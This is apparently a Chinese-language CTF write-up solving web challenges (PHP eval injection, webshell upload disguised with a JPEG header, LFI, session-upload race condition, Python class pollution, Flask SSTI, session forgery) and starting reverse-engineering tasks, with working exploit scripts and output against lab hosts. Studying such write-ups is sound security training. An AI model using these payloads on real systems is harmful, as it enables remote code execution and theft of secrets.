function __init(){
    let r = "";
    for(let i of APP_CONFIG.build){
        r += _0x3f(i);
    }
    return r;
}
//输入get_flag(1337)

function _x(){
    let s = "ZWwwczBucw==";
    return atob(s).split("").reverse().join("");
}

window["g"+"et"+"_"+"f"+"l"+"a"+"g"] = function(key){
    if(key !== 1337){
        return "Nope.";
    }

    let p1 = __init();
    let p2 = _x();

    return "flag{" + p1 + "_" + p2 + "}";
};
```

控制台输入`get_flag(1337)`

```
flag{so_urce_sn0s0le}
```

## PHP命令执行

```php
<?php

error_reporting(0);
show_source(__FILE__);

eval("var_dump((Object)$_POST[1]);");
```

因为`eval("var_dump((Object)$_POST[1]);");` 双引号的拼接,可以通过注入`1); system('ls -la /');#`提前闭合`eval()`
也可以`['xx'=>system('ls -la \')]`来注入

```python
import requests

url = "http://ctf.zjutsoft.cn:10088/"
data = {
    "1": "1); system('ls -la /');#"
}

r = requests.post(url, data=data)
print(r.status_code)
print(r.text)
```

```txt
200
 <code><span style="color: #000000">
<br />eval(</span><span style="color: #DD0000">"var_dump((Object)</span><span style="color: #0000BB">$_POST</span><span style="color: #007700">[</span><span style="color: #0000BB">1</span><span style="color: #007700">]</span><span style="color: #DD0000">);"</span><span style="color: #007700">);&nbsp;</span>
</span>
</code>object(stdClass)#1 (1) {
  ["scalar"]=>
  int(1)
}
total 92
drwxr-xr-x   1 root root 4096 Jan  6 20:41 .
drwxr-xr-x   1 root root 4096 Jan  6 20:41 ..
-rwxr-xr-x   1 root root    0 Jan  6 20:41 .dockerenv
drwxr-xr-x   1 root root 4096 Dec 12 20:36 bin
drwxr-xr-x   2 root root 4096 Sep  3  2022 boot
drwxr-xr-x   5 root root  340 Jan  6 20:41 dev
drwxr-xr-x   1 root root 4096 Jan  6 20:41 etc
-rw-r--r--   1 root root   43 Jan  6 20:41 flag.txt
drwxr-xr-x   2 root root 4096 Sep  3  2022 home
drwxr-xr-x   1 root root 4096 Nov 15  2022 lib
drwxr-xr-x   2 root root 4096 Nov 14  2022 lib64
drwxr-xr-x   2 root root 4096 Nov 14  2022 media
drwxr-xr-x   2 root root 4096 Nov 14  2022 mnt
drwxr-xr-x   2 root root 4096 Nov 14  2022 opt
dr-xr-xr-x 392 root root    0 Jan  6 20:41 proc
drwx------   1 root root 4096 Nov 15  2022 root
...
drwxrwxrwt   1 root root 4096 Dec 12 20:58 tmp
drwxr-xr-x   1 root root 4096 Nov 14  2022 usr
drwxr-xr-x   1 root root 4096 Nov 15  2022 var
```

发现`flag.txt`

```python
data_flag = {
    "1": "1); system('cat /flag.txt');#"
}
r_flag = requests.post(url, data=data_flag)
print(r_flag.status_code)
print(r_flag.text)
```

```
flag{56dde4ee-1b49-40bd-b691-0c26522bbee4}
```

## web签到题_request1

```php
<?php

error_reporting(0);
highlight_file(__FILE__);
eval($_REQUEST[$_GET[$_POST[$_COOKIE['Web001']]]]['S']['t']['i']['n']['g']['e']['r'][6][6][6]);
?>
```

cookie -> post -> get -> request
依次传参就行

```python
import requests
url = "http://ctf.zjutsoft.cn:10074/"
payload = {
    'cookies': {'Web001': 'a'},
    'post_data': {'a': 'b'},
    'get_params': {'b': 'c', 'c[S][t][i][n][g][e][r][6][6][6]': "system('ls -la /');"}
}
response = requests.post(url, params=payload['get_params'], data=payload['post_data'], cookies=payload['cookies'])
print(response.status_code)
print(response.text)
```

```python
r_flag = requests.post(url, params={'b': 'c', 'c[S][t][i][n][g][e][r][6][6][6]': "system('cat /flag.txt');"}, data={'a': 'b'}, cookies={'Web001': 'a'})
print(r_flag.status_code)
print(r_flag.text)
```

```
flag{c5dcf3db-8548-442e-b01d-e9556d372cc2}
```

## file_upload2

后端进行文件检查,构造jpg文件头的php代码

```python
import requests
base_url = "http://ctf.zjutsoft.cn:10049/"

def create_image_with_php(php_code):
    jpeg_header = b'\xFF\xD8\xFF\xE0\x00\x10\x4A\x46\x49\x46\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00'
    return jpeg_header + b'\n\n' + php_code.encode('latin-1')
file_ls = "ls.jpg"
php_ls ="""<?php var_dump(scandir('..')); ?>"""
files_ls = {
    'fileToUpload': (file_ls, create_image_with_php(php_ls), 'image/jpeg')
}
response_ls = requests.post(f"{base_url}/upload.php", files=files_ls, data={'submit': 'Upload'})
print(f"上传响应状态码: {response_ls.status_code}")
new_file_url_ls = f"{base_url}/uploads/{file_ls}"
response_ls = requests.get(new_file_url_ls)
print(f"响应状态码: {response_ls.status_code}")
print("响应内容:")
print(response_ls.text)
```

```txt
array(6) {
  [0]=>
  string(1) "."
  [1]=>
  string(2) ".."
  [2]=>
  string(8) "flag.php"
  [3]=>
  string(9) "index.php"
  [4]=>
  string(10) "upload.php"
  [5]=>
  string(7) "uploads"
}
```

发现在uploads的目录里有`flag.php`

```python
filename = "get_flag.jpg"
php_code = """<?php
echo file_get_contents('/var/www/html/flag.php');
?>"""
files = {
    'fileToUpload': (filename, create_image_with_php(php_code), 'image/jpeg')
}
response = requests.post(f"{base_url}/upload.php", files=files, data={'submit': 'Upload'}, timeout=10)
print(f"上传响应状态码: {response.status_code}")
new_file_url = f"{base_url}/uploads/{filename}"
response = requests.get(new_file_url)
print(f"响应状态码: {response.status_code}")
print("响应内容:")
print(response.text)
```

```txt
<?php
$flag = 'ctf{htaccess_is_so_easy_to_bypass}';
if (basename(__FILE__) == basename($_SERVER['SCRIPT_FILENAME'])) {
    http_response_code(403);
    die('403 Forbidden. You cannot access this file directly.');
}

?>
```

```
ctf{htaccess_is_so_easy_to_bypass}
```

其实环境变量里也有flag

```python
filename_env = "get_env.jpg"
php_code = """<?php
system('env')
?>"""
files = {
    'fileToUpload': (filename_env, create_image_with_php(php_code), 'image/jpeg')
}
response = requests.post(f"{base_url}/upload.php", files=files, data={'submit': 'Upload'})
print(f"上传响应状态码: {response.status_code}")
new_file_url = f"{base_url}/uploads/{filename_env}"
response = requests.get(new_file_url)
print(f"响应状态码: {response.status_code}")
print("响应内容:")
print(response.text)
```

```txt
APACHE_CONFDIR=/etc/apache2
HOSTNAME=a8acc329f505
PHP_INI_DIR=/usr/local/etc/php
SHLVL=0
PHP_LDFLAGS=-Wl,-O1 -pie
APACHE_RUN_DIR=/var/run/apache2
PHP_CFLAGS=-fstack-protector-strong -fpic -fpie -O2 -D_LARGEFILE_SOURCE -D_FILE_OFFSET_BITS=64
PHP_VERSION=7.4.33
APACHE_PID_FILE=/var/run/apache2/apache2.pid
GPG_KEYS=42670A7FE4D0441C8E4632349E4FDC074A4EF02D 5A52880781F755608BF815FC910DEB46F53EA312
PHP_ASC_URL=https://www.php.net/distributions/php-7.4.33.tar.xz.asc
PHP_CPPFLAGS=-fstack-protector-strong -fpic -fpie -O2 -D_LARGEFILE_SOURCE -D_FILE_OFFSET_BITS=64
PHP_URL=https://www.php.net/distributions/php-7.4.33.tar.xz
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
APACHE_LOCK_DIR=/var/lock/apache2
LANG=C
APACHE_RUN_GROUP=www-data
APACHE_RUN_USER=www-data
APACHE_LOG_DIR=/var/log/apache2
PWD=/var/www/html/uploads
PHPIZE_DEPS=autoconf 		dpkg-dev 		file 		g++ 		gcc 		libc-dev 		make 		pkg-config 		re2c
PHP_SHA256=924846abf93bc613815c55dd3f5809377813ac62a9ec4eb3778675b82a27b927
APACHE_ENVVARS=/etc/apache2/envvars
FLAG=flag{002cd41b-9d63-48aa-bd33-9b0874051615}
```

```
flag{002cd41b-9d63-48aa-bd33-9b0874051615}
```

看sleep的wp说要改`.htaccess`,其实不需要.

## PHP_request_2

依旧php

```php
<?php

error_reporting(0);
extract($_POST);
eval($$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$$_);
highlight_file(__FILE__);
```

extract($_POST);将键值对变为变量赋值
引用变量套娃
有36个`$`,意味着有35个变量链

```python
import requests
url = "http://ctf.zjutsoft.cn:10098/"
data = {}
payload = "system('ls -al /');system('cat /flag.txt');"
#$_ -> _1 -> _2 -> ... -> _35 -> payload
data['_'] = '_1'
for i in range(1, dollar_count - 1):
    data[f'_{i}'] = f'_{i+1}'
data[f'_{dollar_count - 1}'] = payload
#data = {'_': '_1', '_1': '_2', '_2': '_3', '_3': '_4', '_4': '_5', '_5': '_6', '_6': '_7', '_7': '_8', '_8': '_9', '_9': '_10', '_10': '_11', '_11': '_12', '_12': '_13', '_13': '_14', '_14': '_15', '_15': '_16', '_16': '_17', '_17': '_18', '_18': '_19', '_19': '_20', '_20': '_21', '_21': '_22', '_22': '_23', '_23': '_24', '_24': '_25', '_25': '_26', '_26': '_27', '_27': '_28', '_28': '_29', '_29': '_30', '_30': '_31', '_31': '_32', '_32': '_33', '_33': '_34', '_34': '_35', '_35': "system('ls -al /');system('cat /flag.txt');"}
response = requests.post(url, data=data)
print(response.text)
```

```txt
total 92
drwxr-xr-x   1 root root 4096 Jan  6 23:24 .
drwxr-xr-x   1 root root 4096 Jan  6 23:24 ..
-rwxr-xr-x   1 root root    0 Jan  6 23:24 .dockerenv
drwxr-xr-x   1 root root 4096 Dec 12 20:36 bin
drwxr-xr-x   2 root root 4096 Sep  3  2022 boot
drwxr-xr-x   5 root root  340 Jan  6 23:24 dev
drwxr-xr-x   1 root root 4096 Jan  6 23:24 etc
-rw-r--r--   1 root root   43 Jan  6 23:24 flag.txt
drwxr-xr-x   2 root root 4096 Sep  3  2022 home
drwxr-xr-x   1 root root 4096 Nov 15  2022 lib
drwxr-xr-x   2 root root 4096 Nov 14  2022 lib64
drwxr-xr-x   2 root root 4096 Nov 14  2022 media
drwxr-xr-x   2 root root 4096 Nov 14  2022 mnt
drwxr-xr-x   2 root root 4096 Nov 14  2022 opt
dr-xr-xr-x 389 root root    0 Jan  6 23:24 proc
drwx------   1 root root 4096 Nov 15  2022 root
drwxr-xr-x   1 root root 4096 Nov 15  2022 run
drwxr-xr-x   1 root root 4096 Dec 12 20:36 sbin
drwxr-xr-x   2 root root 4096 Nov 14  2022 srv
dr-xr-xr-x  13 root root    0 Jan  6 23:24 sys
drwxrwxrwt   1 root root 4096 Dec 12 20:58 tmp
drwxr-xr-x   1 root root 4096 Nov 14  2022 usr
drwxr-xr-x   1 root root 4096 Nov 15  2022 var
```

```html
flag{c746481f-002a-4fc2-a723-e2a1f3dfce70}
<code><span style="color: #000000">
<br /></span><span style="color: #0000BB">highlight_file</span><span style="color: #007700">(</span><span style="color: #0000BB">__FILE__</span><span style="color: #007700">);
</span>
</code>
```

```
flag{c746481f-002a-4fc2-a723-e2a1f3dfce70}
```

## PHP_request_3

```php
<?php
highlight_file(__FILE__);
error_reporting(0);
include 'flag.php';
function check($x) {
    if (preg_match('/^\d+$/', $x)) {
        die("no number!");
    }

    $v = intval($x);

    if ($v == 114514 && strlen($x) <= 7) {
        return true;
    }

    return false;
}

if (isset($_GET['id'])) {
    if (check($_GET['id'])) {
        echo $flag;
    } else {
        echo "try harder";
    }
}
```

构造值为114514的id

1. preg_match(‘/^\d+$/‘, $x) - 检查是否为纯数字字符串,如果是则拒绝
2. intval($x) == 114514 - 转换为整数后必须等于 114514
3. strlen($x) <= 7 - 字符串长度不超过 7
   最水的一集

```
"114514 "
" 114514"
"+114514"
"114514a"
"114514\n"
```

等等都行

```bash
curl http://ctf.zjutsoft.cn:10192/?id=%20114514
```

```html
<code><span style="color: #000000">
<br />highlight_file</span><span style="color: #007700">(</span><span style="color: #0000BB">__FILE__</span><span style="co<br /></span><span style="color: #0000BB">error_reporting</span><span style="color: #007700">(</span><span style="color: #0<br />function&nbsp;</span><span style="color: #0000BB">check</span><span style="color: #007700">(</span><span style="color<br />&nbsp;&nbsp;&nbsp;&nbsp;if&nbsp;(</span><span style="color: #0000BB">preg_match</span><span style="color: #007700">(</span><span style="color: #DD0000">'/^\d+$/'</span><span style="color: #007700">,&nbsp;</span><span style="color: #0000BB"><br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;die(</span><span style="color: #DD0000">"no&nbsp;number!"</span><span<br />&nbsp;&nbsp;&nbsp;&nbsp;</span><span style="color: #0000BB">$v&nbsp;</span><span style="color: #007700">=&nbsp;</span><span style="color: #0000BB">intval</span><span style="color: #007700">(</span><span style="color: #0000BB">$x</span><span<br />&nbsp;&nbsp;&nbsp;&nbsp;if&nbsp;(</span><span style="color: #0000BB">$v&nbsp;</span><span style="color: #007700">==&nbsp;</span><span style="color: #0000BB">114514&nbsp;</span><span style="color: #007700">&amp;&amp;&nbsp;</span><span style="color: #0000BB">strlen</span><span style="color: #007700">(</span><span style="color: #0000BB">$x</span><span style="color<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;return&nbsp;</span><span style="color: #0000BB">true</span><span styl<br />if&nbsp;(isset(</span><span style="color: #0000BB">$_GET</span><span style="color: #007700">[</span><span style="colo<br />&nbsp;&nbsp;&nbsp;&nbsp;if&nbsp;(</span><span style="color: #0000BB">check</span><span style="color: #007700">(</span><span style="color: #0000BB">$_GET</span><span style="color: #007700">[</span><span style="color: #DD0000">'id'</span><spa<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;echo&nbsp;</span><span style="color: #0000BB">$flag</span><span style<br />&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;echo&nbsp;</span><span style="color: #DD0000">"try&nbsp;harder"</span<br /></span>nbsp;&nbsp;&nbsp;}
</span>
</code>flag{sn4ke_2026_fr0nt3nd_0nly_9a7f3c2d}
```

```
flag{sn4ke_2026_fr0nt3nd_0nly_9a7f3c2d}
```

## one_by_one

~~还是php~~

```php
 <?php

highlight_file(__FILE__);
include "flag.php";

$q = $_SERVER['QUERY_STRING'];

parse_str($q, $arr);

$result = '';
for ($i = 1; $i <= count($arr); $i++) {
    if (strlen($arr[$i]) > 1) die("太长了！！");
    $result .= $arr[$i];
}

if ($result === "一个接一个") {
    echo "ok";
    echo $flag;
}
```

`parse_str()` 是 PHP 中的一个函数，用于将查询字符串解析为变量。它通常用于处理 URL 查询字符串，将其转换为可以在 PHP 脚本中使用的变量。
`parse_str()` 函数的基本语法如下：

```php
parse_str(string $string, array &$result): void
```

`string`：要解析的输入字符串。
`result`：可选参数。如果提供此参数，解析后的变量将存储在此数组中。
从 PHP 7.2 开始，result 参数是必需的。在 PHP 8.0.0 中，result 参数不再是可选的。

```php
<?php
parse_str("name=Peter&age=43");
echo $name . "<br>"; // 输出：Peter
echo $age; // 输出：43
?>
```

```php
<?php
parse_str("name=Peter&age=43", $myArray);
print_r($myArray);
?>
```

```
Array
(
   [name] => Peter
   [age] => 43
)
```

`strlen()` 是 PHP 中的一个内置函数，用于计算字符串的长度。它返回的是字符串的**字节数**，而不是字符的数量，因此在处理多字节字符（如中文）时需要特别注意。

`strlen()` 的语法如下：

```
strlen(string $string): int
```

参数：需要计算长度的字符串 $string。
返回值：返回字符串的**字节数**。如果字符串为空，则返回 0。

```php
<?php
echo strlen("Shanghai"); // 输出: 8
echo strlen("I love PHP!"); // 输出: 11
?>
```

```php
var_dump(strlen("中文")); // int(6)
var_dump(strlen(true)); // int(1)
var_dump(strlen(false)); // int(0)
var_dump(strlen("\n")); // int(1)
```

还有mb_strlen()函数

```php
<?php
echo mb_strlen("中文", "UTF-8"); // 输出: 2
?>
```

限制每个查询字节为1,可以通过拼接Unicode来实现
UTF-8 编码:
“一” = E4 B8 80
“个” = E4 B8 AA
“接” = E6 8E A5
“一” = E4 B8 80
“个” = E4 B8 AA

```python
import requests
url = "http://ctf.zjutsoft.cn:10153/
target_bytes = "一个接一个".encode('utf-8')
query_parts = []
for i, byte_val in enumerate(target_bytes, start=1):
    query_parts.append(f"{i}=%{byte_val:02X}")
query_string = "&".join(query_parts)
full_url = f"{url}?{query_string}"
response = requests.get(full_url)
print(f"状态码: {response.status_code}")
print(f"响应片段: {response.text}")
```

就是

```
http://ctf.zjutsoft.cn:10153/?1=%E4&2=%B8&3=%80&4=%E4&5=%B8&6=%AA&7=%E6&8=%8E&9=%A5&10=%E4&11=%B8&12=%80&13=%E4&14=%B8&15=%AA
```

```
flag{f9c2a7e1b4d83a6c0e5b72d19a4f6c8e}
```

## Local_File_Inclusion

```php
<?php

highlight_file("index.php");
error_reporting(0);
session_start();

function waf($path){
    $path = str_replace(".","",$path);
    return preg_match("/^[a-z]+/",$path);
}

if(waf($_POST[1])){
    include "file://".$_POST[1];
}

?>
```

强制`file://` 头,又过滤了`.`,根据题目知道使用localhost
构造`payload = "localhost/flag"`

```python
import requests
url = "http://ctf.zjutsoft.cn:10076/"
payload = "localhost/flag"
data = {"1": payload}
response = requests.post(url, data=data)
print(f"状态码: {response.status_code}")
print("响应:")
print(response.text)
```

```
flag{1ea5352c-4923-4a73-9adc-0c117a1af5f5}
```

## 贪吃蛇

直接使用game.js中的函数

```javascript
var _0x51a37f = _0xd0bf;

function _0xd0bf(_0x8ea4f1, _0x153eba) {
    var _0x2d5fff = _0x3a99();
    return _0xd0bf = function (_0x213a01, _0x4437b0) {
        _0x213a01 = _0x213a01 - (-0x24b * 0x3 + 0x1e4d + -0x15f3);
        var _0x1831ec = _0x2d5fff[_0x213a01];
        return _0x1831ec;
    }, _0xd0bf(_0x8ea4f1, _0x153eba);
}

(function (_0x5879ce, _0x490303) {
    var _0x4adf0b = _0xd0bf, _0x14fe61 = _0x5879ce();
    while (!![]) {
        try {
            var _0x3368fa = parseInt(_0x4adf0b(0x17d)) / (0x85b + -0x171f * 0x1 + 0xec5) + parseInt(_0x4adf0b(0x17f)) / (-0xdae * -0x2 + -0x838 + -0x1322) * (parseInt(_0x4adf0b(0x18e)) / (-0x2a4 * 0x4 + 0x1bea + -0x17 * 0xc1)) + -parseInt(_0x4adf0b(0x18f)) / (-0x2062 + -0x1ced * -0x1 + 0x379) + -parseInt(_0x4adf0b(0x17a)) / (-0x1ec3 + 0x201 + 0x1cc7) * (-parseInt(_0x4adf0b(0x189)) / (0x709 + 0x1cb2 + -0x23b5)) + parseInt(_0x4adf0b(0x185)) / (-0x1085 * -0x1 + -0x4 * 0x282 + -0x1 * 0x676) + parseInt(_0x4adf0b(0x179)) / (-0x473 * -0x1 + 0x1989 + -0x1df4) * (parseInt(_0x4adf0b(0x186)) / (0x16 * 0x6d + -0x83 * -0xd + -0x84 * 0x1f)) + -parseInt(_0x4adf0b(0x18d)) / (0x7 * -0x84 + 0x21b2 + -0x1e0c) * (parseInt(_0x4adf0b(0x184)) / (0x17b * -0xd + 0xcf7 + 0x653 * 0x1));
            if (_0x3368fa === _0x490303)
                break;
            else
                _0x14fe61['push'](_0x14fe61['shift']());
        } catch (_0x3c8741) {
            _0x14fe61['push'](_0x14fe61['shift']());
        }
    }
}(_0x3a99, 0x26a17 * -0x2 + 0x334e5 * -0x2 + -0x6 * -0x29f2a));

function _0x3a99() {
    var _0x6365e6 = [
        'eXfuD',
        'yfTdI',
        'charCodeAt',
        'oefsssssub',
        '107261wPkTeG',
        '1935661bzjetL',
        '9OkgpFt',
        'log',
        'length',
        '709338pessOW',
        'dugtipx|Vo',
        '2f~',
        'score',
        '880pmgWkE',
        '612rsBWTd',
        '455396nIHYMm',
        'o`o1\x22`///v',
        '4056824evCFGM',
        '5MYkiiK',
        'efs1qi2ej5',
        'fromCharCo',
        '134328iWOQrn',
        'split',
        '2254sHDwVo'
    ];
    _0x3a99 = function () {
        return _0x6365e6;
    };
    return _0x3a99();
}

function decypher(_0x5d2ae9 = _0x51a37f(0x18a) + _0x51a37f(0x17b) + _0x51a37f(0x190) + _0x51a37f(0x183) + _0x51a37f(0x18b)) {
    var _0x277e4a = _0x51a37f, _0x137bfb = {
            'yfTdI': function (_0x463ef8, _0x28dc0f) {
                return _0x463ef8 < _0x28dc0f;
            },
            'eXfuD': function (_0x7e7ab9, _0x3f1d95) {
                return _0x7e7ab9 - _0x3f1d95;
            }
        }, _0x5bc4fe = _0x5d2ae9[_0x277e4a(0x17e)](''), _0x129a83 = '';
    for (var _0x2bc8d1 = -0xc68 * -0x3 + 0x8db * -0x4 + -0x1cc; _0x137bfb[_0x277e4a(0x181)](_0x2bc8d1, _0x5bc4fe[_0x277e4a(0x188)]); _0x2bc8d1++) {
        var _0x3a0f1b = _0x5bc4fe[_0x2bc8d1][_0x277e4a(0x182)](-0x10 * 0x4d + -0x1f1 + 0x6c1);
        _0x3a0f1b = _0x137bfb[_0x277e4a(0x180)](_0x3a0f1b, -0x6 * 0x52b + 0x1 * 0xb5f + 0x13a4), _0x129a83 += String[_0x277e4a(0x17c) + 'de'](_0x3a0f1b);
    }
    return _0x129a83;
}

console.log("Flag:", decypher());
```

```bash
node .\final_flag.js
```

```
ctfshow{Under0ph1di4n_n0!_...underrrrrta1e}
```

## Pollution1

Python的原型链污染
Python原型链污染的核心在于通过递归函数（如merge）操作类的属性值

```python
def merge(src, dst):
for k, v in src.items():
if hasattr(dst, '__getitem__'):
if dst.get(k) and isinstance(v, dict):
merge(v, dst.get(k))
else:
dst[k] = v
elif hasattr(dst, k) and isinstance(v, dict):
merge(v, getattr(dst, k))
else:
setattr(dst, k, v)
```

通过控制src的内容，可以递归地修改dst的属性值，达到污染的目的。

```python
class Father:
    secret = "hello"

class SonA(Father):
    pass

class SonB(Father):
    pass

instance = SonB()
payload = {
    "__class__": {
        "__base__": {
            "secret": "world"
        }
    }
}

print(SonA.secret) # 输出: hello
print(instance.secret) # 输出: hello

merge(payload, instance)

print(SonA.secret) # 输出: world
print(instance.secret) # 输出: world
```

在上述代码中，通过payload中的__class__和__base__属性，成功将Father类的secret属性从hello修改为world。

```txt
Welcome. Hint: Check out /admin/exec to see how we run system commands. Welcome to the Config Manager. Use POST /update to change settings.
```

在/admin/exec下

```
# ==========================================
# [DEBUG VIEW] Source Code & Current State
# ==========================================

config = {
    "admin_command": "echo 'System is safe'"  # <--- Current Value
}

# Backend Execution Logic:
try:
    output = os.popen(config['admin_command']).read()
    return output
except Exception as e:
    return str(e)

# ==========================================
# [EXECUTION OUTPUT BELOW]
# ==========================================

System is safe
```

参考[博客](https://www.cnblogs.com/Article-kelp/p/17068716.html)
使用 Python Class Pollution (PCP) 污染全局变量 config

```python
import requests
import json

url = "http://ctf.zjutsoft.cn:10111"
payload = {
    "__init__": {
        "__globals__": {
            "config": {
                "admin_command": "cat /flag"
            }
        }
    }
}
res = requests.post(f"{url}/update", json=payload)
print(f"Update response: {res.text}")
res = requests.get(f"{url}/admin/exec")
print(res.text)
```

```
Update response: {"message":"Config updated","status":"success"}

# ==========================================
# [DEBUG VIEW] Source Code & Current State
# ==========================================

config = {
    "admin_command": "cat /flag"  # <--- Current Value
}

# Backend Execution Logic:
try:
    output = os.popen(config['admin_command']).read()
    return output
except Exception as e:
    return str(e)

# ==========================================
# [EXECUTION OUTPUT BELOW]
# ==========================================

CTF{Py7h0n_Cl4ss_P0llu7i0n_1s_Fun}
```

```
CTF{Py7h0n_Cl4ss_P0llu7i0n_1s_Fun}
```

## 登录框的秘密

登入框输入`{{114+514}}`得到`Hello 628`知道是flask
参考[博客](https://www.cnblogs.com/lamaper/p/19238664)
有40字符限制的原型链污染
输入

```
{{lipsum.__globals__.os.environ}}
```

环境变量里有

```
flag{094e676b-856a-496e-b18e-93f15f684f4c}
```

但这个不是答案(气)
正常构造都超过40,这很难受了
但是发现其实分开注入()

```python
import requests

url = "http://ctf.zjutsoft.cn:10177/"
# payload = "{{config.x.os.popen('ls /').read()}}"
payload = "{{config.x.os.popen('nl /flag').read()}}" #刚好40
requests.get(url, params={'user': "{{config.update(x=lipsum.__globals__)}}"}) #注入x的配置
r = requests.get(url, params={'user': payload})
print(f"Status: {r.status_code}")
print(f"Content:{r.text}")
```

```
flag{ssti_flag_here_2026}
```

## upload3 (未解出)

```php
<?php
// index.php
session_start();

$file = $_GET['file'];

// 题目描述：Flag 在 /flag.php，但是你需要 Webshell 才能读取。
// 提示：没有上传功能？PHP 自身也是会处理上传的哦。

if (isset($file)) {
    // 简单的过滤，防止直接读取 flag，强迫使用 Webshell
    if (strpos($file, 'flag') !== false) {
        die("No flag for you directly!");
    }

    // 必须是存在的文件
    if (file_exists($file)) {
        include($file);
    } else {
        echo "File not found.";
    }
} else {
    highlight_file(__FILE__);
}
?>
```

条件竞争攻击
PHP 在处理 multipart/form-data 时会自动生成临时文件,并且某些信息会被写入 session 文件
当：`session.upload_progress.enabled = On`
PHP 会把上传进度信息写进：`/tmp/sess_<PHPSESSID>`

```bash
curl -i http://ctf.zjutsoft.cn:10060/
```

得到

```
Set-Cookie: PHPSESSID=91edf517346fd01502afa7da71ed6798
```

🐏的代码

```python
import requests
import threading
import io
url = "http://ctf.zjutsoft.cn:10060/"
sess_id = "91edf517346fd01502afa7da71ed6798"
session_file = f"/tmp/sess_{sess_id}"
# 构造一个 1MB 的大文件，延长上传时间
big_file = b"a" * 1024 * 1024

# 攻击 Payload：利用 readfile 直接读取 php 源码
tag = "EXPL_SUCCESS"
payload = f"<?php echo '{tag}'; echo '[ROOT_FLAG]:'; readfile('/flag'); echo '[LOCAL_PHP]:'; readfile('flag.php'); die(); ?>"

def write():
    while True:
        data = {"PHP_SESSION_UPLOAD_PROGRESS": payload}
        files = {"file": ("shell.php", io.BytesIO(big_file))}
        try:
            requests.post(url, data=data, files=files, cookies={"PHPSESSID": sess_id})
        except:
            pass

def read():
    while True:
        try:
            r = requests.get(url, params={"file": session_file}, cookies={"PHPSESSID": sess_id})
            if tag in r.text:
                print("\n\n[!!!] 捕获成功！内容如下：")
                print(r.text.split(tag)[1].split("<code>")[0])
                import os
                os._exit(0)
            else:
                print(".", end="", flush=True)
        except:
            pass

print(f"[*] 目标路径: {session_file}")

# 开启 10 个写线程，10 个读线程
for _ in range(10):
    threading.Thread(target=write).start()
for _ in range(10):
    threading.Thread(target=read).start()
```

```
[*] 目标路径: /tmp/sess_91edf517346fd01502afa7da71ed6798

[!!!] 捕获成功！内容如下：
[ROOT_FLAG]:flag{d4d23294-8731-4332-877a-da331a97068a}
[LOCAL_PHP]:<?php

$flag = "CTF{SeSSioN_UpLoAd_PrOgReSS_RaCe_WiNnEr}";

// 阻止直接访问此文件
if (basename(path: __FILE__) == basename($_SERVER['SCRIPT_FILENAME'])) {
    http_response_code(403);
    die('403 Forbidden. You cannot access this file directly.');
}

?>
```

## Pollution2 (未解出)

登录框,查看源码

```javascript
// 选手看到这个函数，应该意识到可以通过 JSON 控制后端对象的属性
function toggleTheme() {
    const isDark = document.body.style.backgroundColor === 'rgb(51, 51, 51)';
    const newColor = isDark ? '#f0f0f0' : '#333333';

    // 发送 JSON 配置
    fetch('/set_preferences', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({
            "color": newColor
        })
    }).then(res => res.json()).then(data => {
        if(data.status === 'success') {
            document.body.style.backgroundColor = newColor;
        }
    });
}
```

污染`/set_preferences`
还是🐏的:

```bash
curl -X POST -H "Content-Type: application/json" \json" \
     -d '{"__init__": {"__globals__": {"SECRET_KEY": "123", "app": {"config": {"SECRET_KEY": "ctf"}}}}}' \
     http://ctf.zjutsoft.cn:10001/set_preferences
```

```
{"msg":"Preferences saved","status":"success"}
```

flask-unsign伪造session

```bash
flask-unsign --sign --cookie "{'is_admin': True, 'user': 'admin'}" --secret "ctf" --no-literal-eval
```

```
eyJpc19hZG1pbiI6dHJ1ZSwidXNlciI6ImFkbWluIn0.aV1cWA.HDD-mH8xlh9hQEX95ihnrYFn7go
```

修改cookie
访问<http://ctf.zjutsoft.cn:10001/admin>
得到

```
Flag: CTF{Fake_L0g1n_Re4l_P0llu7i0n}
```

# Reverse

## reverse_1

`vcruntime140d.dll`需要 Visual Studio 2015 调试版本
直接上IDA Pro
核心代码在`main_0`

```
loc_140011948:
lea     rcx, aInputTheFlag ; "input the flag:"
call    sub_1400111D1
lea     rdx, [rbp+130h+Str1]
lea     rcx, a20s       ; "%20s"
call    sub_14001128F
lea     rcx, Str2       ; "Stinger_offer"
call    j_strlen
mov     r8, rax         ; MaxCount
lea     rdx, Str2       ; "Stinger_offer"
lea     rcx, [rbp+130h+Str1] ; Str1
call    cs:strncmp
test    eax, eax
jz      short loc_140011996
```

Str2是`Stinger_offer`
或者看

```
.data:000000014001C000 Str2            db 'Stinger_offer',0    ; DATA XREF: main_0+4B↑o
```

```
.text:0000000140011900 loc_140011900:                          ; CODE XREF: main_0+36↑j
.text:0000000140011900                 movsxd  rax, [rbp+130h+var_12C]
.text:0000000140011904                 mov     [rbp+130h+var_28], rax
.text:000000014001190B                 lea     rcx, Str2       ; "Stinger_offer"
.text:0000000140011912                 call    j_strlen
.text:0000000140011917                 mov     rcx, [rbp+130h+var_28]
.text:000000014001191E                 cmp     rcx, rax
.text:0000000140011921                 ja      short loc_140011948
.text:0000000140011923                 movsxd  rax, [rbp+130h+var_12C]
.text:0000000140011927                 lea     rcx, Str2       ; "Stinger_offer"
.text:000000014001192E                 movsx   eax, byte ptr [rcx+rax]
.text:0000000140011932                 cmp     eax, 6Fh ; 'o'
.text:0000000140011935                 jnz     short loc_140011946
.text:0000000140011937                 movsxd  rax, [rbp+130h+var_12C]
.text:000000014001193B                 lea     rcx, Str2       ; "Stinger_offer"
.text:0000000140011942                 mov     byte ptr [rcx+rax], 30h ; '0'
```

说明把`Str2`的o替换成0

```
Stinger{Stinger_0ffer}
```

## pyc

随便找个pyc逆向工具比如`uncompyle6`

```python
import base64, hashlib

def cal(arg):
    return (arg & 1) + ((arg & 4) >> 2) + ((arg & 16) >> 4) + ((arg & 32) >> 5) + ((arg & 128) >> 7)

v0 = [
 40, 42, 65, 67, 68, 2, 64, 70, 96, 98, 181, 7, 10, 64, 23, 17,
